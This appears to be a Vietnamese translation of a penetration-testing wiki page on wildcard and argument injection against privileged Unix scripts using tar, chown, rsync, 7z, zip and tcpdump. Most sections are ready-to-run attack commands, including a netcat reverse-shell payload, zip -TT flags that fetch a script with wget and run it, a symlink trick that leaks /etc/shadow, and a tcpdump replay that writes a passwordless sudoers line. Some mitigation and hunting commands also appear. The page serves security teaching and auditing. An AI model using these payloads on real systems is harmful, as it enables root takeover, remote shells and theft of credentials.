# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Thủ thuật né wildcard

{{#include ../../banners/hacktricks-training.md}}

> Wildcard (còn gọi là *glob*) **chèn đối số** xảy ra khi một tập lệnh có đặc quyền chạy một tệp nhị phân Unix như `tar`, `chown`, `rsync`, `zip`, `7z`, … cùng với ký tự đại diện không được đặt trong dấu nháy như `*`.  
> Vì shell mở rộng ký tự đại diện **trước** khi thực thi tệp nhị phân, kẻ tấn công có thể tạo tệp trong thư mục làm việc có thể tạo tên tệp bắt đầu bằng `-` để chúng được diễn giải là **tùy chọn thay vì dữ liệu**, qua đó lén đưa vào các cờ tùy ý hoặc thậm chí cả lệnh.<sup>[[6]](#references)</sup>
> Trang này tổng hợp các kỹ thuật hữu ích và nghiên cứu mới nhất đến năm 2026.

Để tìm các tác vụ có đặc quyền, xem [cron và bộ hẹn giờ systemd](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Để tìm hiểu về mức độ phơi nhiễm rsync riêng của daemon, xem [kiểm thử xâm nhập rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## chown / chmod

Bạn có thể **sao chép chủ sở hữu/nhóm hoặc các bit quyền từ một tệp tham chiếu** bằng cách lợi dụng cờ `--reference` khi wildcard mở rộng thành một tên tệp trông giống tùy chọn.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Khi root sau đó thực thi lệnh như sau:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

`--reference=.drf.php` được mở rộng sẽ ghi đè chủ sở hữu/chế độ được chỉ định rõ ràng, khiến các tệp phù hợp kế thừa siêu dữ liệu từ `.drf.php` (và với thiết lập ở trên, cho phép kẻ tấn công ghi vào chúng).<sup>[[6]](#references)</sup>

Hãy xem xét toàn bộ trình trợ giúp có đặc quyền, không chỉ dòng `chown` của nó. Việc thay đổi quyền sở hữu có thể xóa các bit set-user-ID hoặc set-group-ID; [POSIX quy định trường hợp có đặc quyền là phụ thuộc vào cách triển khai](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Lệnh `chmod` chạy sau đó trong cùng tác vụ có thể khôi phục các bit này trên những tệp đã được chọn trước đó, làm thay đổi kết quả. Hãy xác nhận thứ tự lệnh thực tế, thư mục glob có thể ghi, cách xử lý tệp và liên kết bị ảnh hưởng, chủ sở hữu và chế độ sau cùng, cũng như việc hệ thống tệp có áp dụng set-user-ID hay không trước khi xem đây là một đường dẫn dẫn đến đặc quyền thực thi. Nếu không đọc được trình trợ giúp, các bước đó vẫn chưa rõ.

*PoC và công cụ*: [`wildpwn`](https://github.com/localh0t/wildpwn) (tấn công kết hợp).<sup>[[7]](#references)</sup>
Xem thêm bài nghiên cứu kinh điển của DefenseCode để biết chi tiết.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` trong tập lệnh có đặc quyền

Hãy xem xét một tập lệnh chạy bằng root sao chép từ thư mục làm việc do người gọi chọn bằng glob trần, chẳng hạn `cp .version * /etc/app/staged/`, trong trường hợp người dùng có đặc quyền thấp hơn có thể tạo tên tệp tại đó. GNU `cp` có thể phân tích tên tệp bắt đầu bằng dấu gạch ngang, được mở rộng từ `*`, như một tùy chọn. Tùy chọn `--preserve=mode` có thể giữ lại các bit chế độ của tệp nguồn trên bản sao mới, còn `--target-directory` có thể thay đổi đích sao chép. Cần xác minh nhánh tập lệnh chính xác, trạng thái đích, đặc quyền hiệu lực, chính sách hệ thống tệp và hành vi của GNU `cp` để xác nhận một trong hai tác động; chỉ riêng nội dung quy tắc sudo hoặc tập lệnh không chứng minh được việc nâng quyền. Thêm tiền tố `./` vào toán hạng hoặc kết thúc việc phân tích tùy chọn bằng `--` sẽ ngăn cách hiểu tên bắt đầu bằng dấu gạch ngang này đối với GNU `cp` ([Câu hỏi thường gặp về GNU Coreutils](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [Tài liệu hướng dẫn `cp`](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Thực thi các lệnh tùy ý bằng cách lợi dụng tính năng **checkpoint** của GNU tar và các hành động checkpoint.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Khi root chạy chẳng hạn `tar -czf /root/backup.tgz *`, `shell.sh` sẽ được thực thi với quyền root.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>Ghi đè bộ nén bsdtar / macOS: lưu ý

`tar` mặc định trên các phiên bản macOS gần đây (dựa trên `libarchive`) *không* cung cấp giao diện `--checkpoint` của GNU tar, nhưng bsdtar có tài liệu hướng dẫn về **--use-compress-program** để chọn một bộ nén bên ngoài.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Khi một tập lệnh có đặc quyền chạy `tar -cf backup.tar *`, lệnh này chọn `sh` thông qua `PATH` của nạn nhân và bsdtar khởi chạy nó làm bộ nén.<sup>[[11]](#references)</sup> Điều này chứng minh có thể chèn tùy chọn, nhưng tự nó không phải là một phương thức thực thi lệnh tùy ý đáng tin cậy: tên tệp được tạo bởi ký tự đại diện không thể chứa `/`, và bsdtar cung cấp dữ liệu lưu trữ thay vì một lệnh shell do kẻ tấn công lựa chọn. Để thực thi mã, còn cần một tệp thực thi có thể kiểm soát được, được tìm thấy qua `PATH`, hoặc một kênh đối số khác có thể chỉ định một chương trình hữu ích.

---

## rsync

`rsync` cho phép bạn ghi đè shell từ xa hoặc tệp nhị phân từ xa thông qua các cờ dòng lệnh như `-e` và `--rsync-path`.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Nếu sau đó root lưu trữ thư mục bằng `rsync -az * backup:/srv/`, cờ được chèn có thể chạy một shell thông qua cơ chế shell từ xa.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (chế độ `rsync`).

---

## 7-Zip / 7z / 7za

Ngay cả khi tập lệnh có đặc quyền *để phòng ngừa* thêm tiền tố `--` vào ký tự đại diện (nhằm ngăn phân tích tùy chọn), CLI của 7-Zip vẫn chấp nhận **tệp danh sách tệp** khi thêm tiền tố `@` vào tên tệp. Kết hợp cách này với một liên kết tượng trưng cho phép bạn *làm rò rỉ các tệp tùy ý*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Nếu root thực thi một lệnh như sau:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip sẽ cố đọc `root.txt` (→ `/etc/shadow`) dưới dạng tệp danh sách và dừng lại, **in nội dung ra stderr**.<sup>[[13]](#references)</sup>

Cách này vẫn hoạt động với `-- *` vì CLI của 7-Zip chấp nhận rõ ràng cả tên tệp thông thường lẫn `@listfiles` làm đầu vào vị trí, nên tên tệp nguyên văn như `@root.txt` vẫn được xử lý đặc biệt.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Chèn lệnh qua tên lưu trữ trong Info-ZIP `zip -T`

Một điểm khai thác khác xuất hiện khi một trình bao bọc có đặc quyền **kiểm tra một tệp lưu trữ mang tên do kẻ tấn công đặt** bằng `zip -T`, ngay cả khi trình bao bọc truyền tên đó dưới dạng một đối số được đặt trong dấu nháy kép và không bao giờ mở rộng `*`. Các bản dựng Info-ZIP trên Unix bị ảnh hưởng sẽ nội suy đường dẫn của tệp lưu trữ vào lệnh dùng để gọi trình kiểm tra. Các ký tự đặc biệt của shell trong **tên tệp** lưu trữ—không phải mục trong tệp lưu trữ hay tùy chọn `-TT` được chèn vào—sau đó có thể thực thi dưới danh tính của trình bao bọc.<sup>[[19]](#references)[[20]](#references)</sup>

Kiểm tra trạng thái bản vá của gói đã cài đặt: Debian đã khắc phục lỗi này trong `zip` 3.0-16, còn các bản vá ngược của nhà cung cấp có thể dùng phiên bản khác. Bản dựng `zip` của macOS không bị ảnh hưởng theo báo cáo ban đầu.<sup>[[19]](#references)[[21]](#references)</sup>

Trong một thư mục kiểm thử dùng một lần trên bản dựng bị ảnh hưởng, phép thăm dò vô hại này tạo một tệp lưu trữ có tên tệp theo nghĩa đen chứa cú pháp shell, rồi yêu cầu `zip -T` kiểm tra tệp đó. Tệp dấu hiệu chứng minh rằng lệnh của trình kiểm tra đã được shell diễn giải; thao tác này **không** đòi hỏi phải kiểm soát nội dung của tệp lưu trữ ngoài việc tạo một tệp lưu trữ hợp lệ.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Tên tệp thành viên trông giống tùy chọn

Có hai nguyên thủy thực tiễn khác khi một ứng dụng truyền tên tệp do người dùng kiểm soát cho `zip` (thông qua ký tự đại diện hoặc bằng cách liệt kê tên mà không có `--`). Các cách này đòi hỏi kiểm soát các đối số được truyền dưới dạng *thành viên* , thay vì đường dẫn kho lưu trữ.<sup>[[2]](#references)[[3]](#references)</sup>

- Thực thi mã từ xa qua móc kiểm thử: `-T` bật chế độ “kiểm thử tệp lưu trữ” và `-TT <cmd>` thay thế chương trình kiểm thử bằng một chương trình tùy ý (dạng dài: `--unzip-command <cmd>`). Nếu có thể chèn tên tệp bắt đầu bằng `-`, hãy chia các cờ thành những tên tệp riêng biệt để cách phân tích tùy chọn ngắn hoạt động.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Ghi chú
- ĐỪNG thử dùng một tên tệp duy nhất như `'-T -TT <cmd>'` — các tùy chọn ngắn được phân tích theo từng ký tự và cách đó sẽ thất bại. Hãy dùng các token riêng như minh họa.<sup>[[3]](#references)</sup>
- Nếu ứng dụng loại bỏ dấu gạch chéo khỏi tên tệp, hãy tải từ một máy chủ/tên IP trần (đường dẫn mặc định `/index.html`) và lưu cục bộ bằng `-O`, sau đó thực thi.<sup>[[3]](#references)</sup>
- Bạn có thể gỡ lỗi quá trình phân tích bằng `-sc` (hiển thị argv đã xử lý) hoặc `-h2` (trợ giúp chi tiết hơn) để hiểu các token của bạn được xử lý như thế nào.<sup>[[3]](#references)</sup>

Ví dụ (hành vi cục bộ trên zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Rò rỉ/trích xuất dữ liệu: Nếu lớp web phản hồi bằng stdout/stderr của `zip` (thường gặp ở các lớp bọc sơ sài), các cờ được chèn như `--help` hoặc lỗi do tùy chọn không hợp lệ sẽ xuất hiện trong phản hồi HTTP, xác nhận việc chèn dòng lệnh và hỗ trợ tinh chỉnh tải trọng.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Các ứng viên bổ sung để chèn tùy chọn

Khi một wrapper có đặc quyền mở rộng thư mục có quyền ghi bằng ký tự đại diện, các hook tùy chọn được ghi nhận này đáng để kiểm tra.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Tệp nhị phân | Cờ để khai thác | Tác động |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Truyền chuỗi lệnh cho shell |
| `git`   | `-c core.sshCommand=<cmd>` | Dùng `<cmd>` thay cho SSH khi Git fetch/push |
| `scp`   | `-S <program>` | Dùng chương trình kết nối tương thích SSH khác |

Các cơ chế này là những mục hữu ích cần kiểm tra ngoài các trường hợp kinh điển *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Săn tìm wrapper và tác vụ dễ bị tấn công

Các nghiên cứu tình huống gần đây và hướng dẫn phát hiện cho thấy việc chèn wildcard/argv không còn chỉ là vấn đề **cron + tar** nữa.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> Cùng một loại lỗi này liên tục xuất hiện trong:

- các tính năng web "tải mọi thứ dưới dạng zip/tar" từ thư mục tải lên do kẻ tấn công kiểm soát
- các shell gỡ lỗi của nhà cung cấp/thiết bị chuyên dụng có wrapper **tcpdump** với các trường tên tệp/bộ lọc do kẻ tấn công kiểm soát
- các tác vụ sao lưu hoặc xoay vòng gọi `tar`, `rsync`, `7z`, `zip`, `chown` hoặc `chmod` trên thư mục có quyền ghi

Các lệnh phân loại nhanh hữu ích (lệnh gọi `pspy` sử dụng các cờ sự kiện tiến trình/tệp và khoảng thời gian được tài liệu hướng dẫn).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Quy tắc kinh nghiệm nhanh:

- `-- *` là cách khắc phục tốt cho nhiều công cụ GNU, nhưng **không phải** cho `7z`/`7za` vì `@listfiles` được phân tích riêng.<sup>[[13]](#references)</sup>
- Với `zip`, hãy tìm các wrapper liệt kê trực tiếp tên tệp do người dùng kiểm soát; việc tách tùy chọn ngắn (`-T` + `-TT <cmd>`) vẫn hoạt động ngay cả khi không có glob của shell.<sup>[[2]](#references)[[3]](#references)</sup>
- Với `tcpdump`, hãy đặc biệt chú ý đến các wrapper cho phép bạn kiểm soát **tên tệp đầu ra**, **cài đặt xoay vòng** hoặc đối số **phát lại tệp ghi bắt gói** .<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>Hook xoay vòng của tcpdump (-G/-W/-z): RCE thông qua chèn argv trong wrapper

Khi một shell bị hạn chế hoặc wrapper của nhà cung cấp tạo dòng lệnh `tcpdump` bằng cách nối các trường do người dùng kiểm soát (ví dụ: tham số "tên tệp") mà không trích dẫn/kiểm tra nghiêm ngặt, bạn có thể lén đưa thêm các cờ `tcpdump`. Sự kết hợp giữa `-G` (xoay vòng theo thời gian), `-W` (giới hạn số lượng tệp) và `-z <cmd>` (lệnh chạy sau khi xoay vòng) cho phép thực thi lệnh tùy ý với tư cách người dùng chạy tcpdump (thường là root trên các thiết bị chuyên dụng).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Bạn có thể tác động đến `argv` được truyền cho `tcpdump` (ví dụ: thông qua wrapper như `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- Wrapper không làm sạch khoảng trắng hoặc các token bắt đầu bằng `-` trong trường tên tệp.<sup>[[4]](#references)</sup>

PoC kinh điển (thực thi tập lệnh reverse shell từ một đường dẫn có quyền ghi).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` xoay vòng mỗi giây, còn `-W 1` dừng sau khi xoay vòng một tệp; bản ghi phải nhận được một gói tin phù hợp trước khi xoay vòng.<sup>[[18]](#references)</sup>
- `-z <cmd>` chạy lệnh sau khi xoay vòng một lần cho mỗi lần xoay vòng và truyền đường dẫn tệp lưu đã đóng làm đối số; hãy đảm bảo cách xử lý đối số của tập lệnh/trình thông dịch khớp với payload của bạn.<sup>[[18]](#references)</sup>

Các biến thể không cần phương tiện lưu trữ tháo rời:

- Nếu bạn có bất kỳ cách nào khác để ghi tệp (ví dụ: một trình bao bọc lệnh riêng cho phép chuyển hướng đầu ra), hãy đặt tập lệnh của bạn vào một đường dẫn đã biết rồi kích hoạt `-z /path/script.sh`; nếu cần, hãy để tập lệnh tự gọi `/bin/sh`.<sup>[[18]](#references)</sup>
- Nếu trình bao bọc của nhà cung cấp cho phép bạn chọn đường dẫn xoay vòng, chỉ kiểm tra quyền kiểm soát đường dẫn đó khi kết hợp với lệnh sau khi xoay vòng có diễn giải đối số tệp lưu; chỉ kiểm soát đường dẫn thì không thực thi nội dung tệp.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump có ký tự đại diện/đối số bổ sung → ghi/đọc tùy ý và quyền root

Mẫu sudoers phản thực tiễn:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

Quy tắc này để ngỏ một số tùy chọn theo trình phân tích cú pháp được tài liệu hóa của tcpdump:<sup>[[3]](#references)[[18]](#references)</sup>
- Ký tự đại diện `*` và các mẫu dễ dãi chỉ giới hạn đối số `-w` đầu tiên. `tcpdump` chấp nhận nhiều tùy chọn `-w`; tùy chọn cuối cùng sẽ có hiệu lực.<sup>[[3]](#references)[[18]](#references)</sup>
- Quy tắc không cố định các tùy chọn khác, nên vẫn cho phép `-Z`, `-r`, `-V`, v.v.<sup>[[3]](#references)[[18]](#references)</sup>

Các nguyên thủy liên quan được ghi lại bên dưới.<sup>[[3]](#references)[[18]](#references)</sup>
- Ghi đè đường dẫn đích bằng `-w` thứ hai (đối số đầu tiên chỉ nhằm đáp ứng sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Dùng duyệt đường dẫn bên trong `-w` đầu tiên để thoát khỏi cây thư mục bị giới hạn.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Ép quyền sở hữu đầu ra bằng `-Z root` (tạo tệp thuộc sở hữu root ở bất kỳ đâu).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Ghi theo cấu trúc PCAP bằng cách phát lại một bản ghi bắt gói được tạo sẵn qua `-r`. Đầu ra `-w` bao gồm các tiêu đề PCAP dạng nhị phân, vì vậy đây **không** phải là cách ghi tùy ý từng byte chính xác nói chung. Một trình đọc văn bản như sudoers vẫn có thể chấp nhận dòng tải trọng ở phía sau dù từ chối tiêu đề vì cú pháp không hợp lệ; hãy xác minh hành vi của trình đọc đó trước khi dựa vào cách ghi này.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Phát lại PCAP có chứa một dòng sudoers</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Đọc tệp tùy ý/rò rỉ bí mật bằng `-V <file>` (diễn giải danh sách các tệp lưu). Thông báo lỗi thường lặp lại các dòng, làm rò rỉ nội dung.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: Chèn đối số zip để RCE + leo thang đặc quyền do cấu hình sai sudo của tcpdump](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - Chuỗi khai thác đầy đủ](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - Phát hiện khả năng gọi shell qua chèn ký tự đại diện](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Trở lại tương lai: Ký tự đại diện Unix tung hoành (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [Lệnh gọi `chown` của GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [Lệnh gọi `chmod` của GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [Checkpoint của GNU tar](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [Hướng dẫn sử dụng bsdtar(1)](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [Hướng dẫn sử dụng rsync(1)](https://download.samba.org/pub/rsync/rsync.1)
- [13] [Cú pháp dòng lệnh 7-Zip](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [Hướng dẫn sử dụng flock(1)](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [Hướng dẫn sử dụng `scp` của OpenBSD](https://man.openbsd.org/scp)
- [18] [Hướng dẫn sử dụng tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Lệnh tiêm qua tùy chọn test của Info-ZIP](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - Tiết lộ lệnh tiêm qua tùy chọn test của Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - Khắc phục lỗ hổng chèn lệnh trong Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
